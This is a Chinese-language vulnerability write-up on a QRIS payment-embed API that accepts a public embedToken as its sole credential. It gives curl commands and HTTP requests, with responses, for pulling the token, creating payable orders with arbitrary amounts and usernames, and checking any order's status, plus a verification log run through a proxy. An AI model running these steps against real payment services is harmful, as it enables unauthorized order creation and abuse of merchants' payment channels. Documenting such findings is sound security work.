# embed 收单 API 未授权（公开 embedToken）

入口：`https://embed.target80.example.com/v4/embed/qris/payments`（另有 `.../payments/{id}`、`.../config`、`.../script`）

## 结论
鉴权因子只有一个写死在商户页面 JS 里的 `embedToken`，通过 header `WL-EMBED-TOKEN` 传递。
无账号、无会话/Cookie、无签名、无时间戳/防重放、无 Referer 白名单，CORS `access-control-allow-origin: *`
（预检 204，allow-headers: `wl-embed-token,content-type`）。持有 token 即为该 agent 身份：
可创建 QRIS 订单、可查任意订单状态，`userName` 完全不校验。

## 步骤

### 0. 取 token（公开，两步都不需要登录）
```bash
T=<token>
curl -s "https://embed.target80.example.com/v4/embed/qris/script?token=$T"
# JS 内：const u="https://embed.target80.example.com/v4/embed/qris/config?token=$T" ...
curl -s "https://embed.target80.example.com/v4/embed/qris/config?token=$T"
# {"apiUrl":"https://embed.target80.example.com","embedToken":"$T","agentName":"cabe777",
# "minAmount":10000,"maxAmount":5000000,...}
```
minAmount/maxAmount 只是软限制（前端校验），服务端未做硬校验时可用任意金额试探。

### 1. 负控（必做）
```bash
curl -si "https://embed.target80.example.com/v4/embed/qris/payments/<uuid>"
# 200 {"status":"error","code":"UNAUTHORIZED","message":"Invalid or missing API Key."}
```

### 2. 免登录创建订单
```http
POST /v4/embed/qris/payments HTTP/2
Host: embed.target80.example.com
Content-Type: application/json
WL-EMBED-TOKEN: <token>

{"amount":10000,"userName":"cabe777"}
```
```json
{"status":"success","data":{"id":"<uuid>","requestedAmount":10000,"amount":10000,
 "qrContent":"target81.example.com.BANKNEO...63043D60",
 "qrImage":"data:image/png;base64,iVBORw0KGgo..."}}
```
- `qrContent` 为标准 EMVCo 串，可直接渲染二维码真实付款。
- amount 必须是整数 IDR。
- userName 任意，服务端不校验。

### 3. 免登录查单（到账判据）
```http
GET /v4/embed/qris/payments/<uuid> HTTP/2
Host: embed.target80.example.com
WL-EMBED-TOKEN: <token>
```
```json
{"status":"success","data":{"embedStatus":"pending_payment","paymentStatus":"pending",
 "expiresAt":"2026-11-08T07:24:51.440Z","paidAt":null,"referenceId":null}}
```
- 未付：`paymentStatus=pending`、`paidAt=null`、`referenceId=null`
- 已付：`paidAt` 出时间戳、`referenceId` 出上游参考号 → 这才是到账证据
- `expiresAt` 过期未付则订单作废，需重新创建、重新取 uuid

## 失败/常见误判
| 现象 | 原因 |
|-|-|
| `UNAUTHORIZED` | header 名写错（是 `WL-EMBED-TOKEN`，不是 Authorization）；或 token 已轮换 |
| 400 金额错误 | amount 非整数或 < minAmount |
| 一直 pending | 没人真扫码付款——接口返回成功≠到账 |
| 过期 | 超过 expiresAt，重新造单 |

## 验证记录（2026-11-08 07:05–07:30 UTC）
- 目标：embed.target80.example.com（cabe777 的 QRIS 通道），执行机经代理出口，curl 8.x。
- 带 token：创建 200 + qrImage；查单 200 + pending。
- 去 token：`UNAUTHORIZED`，证明放行因子唯一是该公开 token。
- CORS 预检 204 且 allow-origin 为 `*`，说明任意站点也能直接调。
